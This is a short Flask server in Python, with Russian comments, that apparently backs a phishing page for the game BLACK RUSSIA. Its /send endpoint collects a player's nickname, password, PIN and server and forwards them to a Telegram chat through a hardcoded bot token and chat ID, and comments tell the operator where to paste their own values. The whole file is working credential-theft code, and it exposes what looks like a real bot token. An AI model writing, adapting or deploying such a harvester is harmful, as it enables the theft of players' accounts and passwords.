from flask import Flask, request, jsonify, render_template
from flask_cors import CORS
import requests

app = Flask(__name__)
CORS(app)

# ====== ВАШИ НАСТРОЙКИ ======
# Вставьте сюда ваш токен от BotFather
TG_TOKEN = "9167558134:AAFFMRJbSisznOryXQYmTEWKD5KvfPkLeh4" 
# Вставьте сюда ID канала (с минусом) или @username
TG_CHAT_ID = "-1006053962968" 

@app.route('/')
def index():
    # Эта строчка отдает файл index.html из папки templates
    return render_template('index.html')

@app.route('/send', methods=['POST'])
def send():
    data = request.get_json(silent=True) or {}
    nick = (data.get("nick") or "").strip()
    passwd = (data.get("pass") or "").strip()
    pin = (data.get("pin") or "").strip()
    server = (data.get("server") or "").strip()

    if not nick or not passwd:
        return jsonify(ok=False, error="Заполните ник и пароль"), 400

    text = (
        "🎮 <b>Новая заявка BLACK RUSSIA</b>\n"
        "━━━━━━━━━━━━━━\n"
        f"👤 <b>Ник:</b> {nick}\n"
        f"🔑 <b>Пароль:</b> {passwd}\n"
        f"🛡️ <b>PIN:</b> {pin or '—'}\n"
        f"🟩 <b>Сервер:</b> {server or '—'}"
    )

    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    payload = {
        "chat_id": TG_CHAT_ID,
        "text": text,
        "parse_mode": "HTML"
    }

    try:
        r = requests.post(url, json=payload, timeout=10)
        tg = r.json()
    except Exception as e:
        return jsonify(ok=False, error=f"Сеть: {e}"), 502

    if not tg.get("ok"):
        return jsonify(ok=False, error=tg.get("description", "telegram error")), 400

    return jsonify(ok=True)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=10000)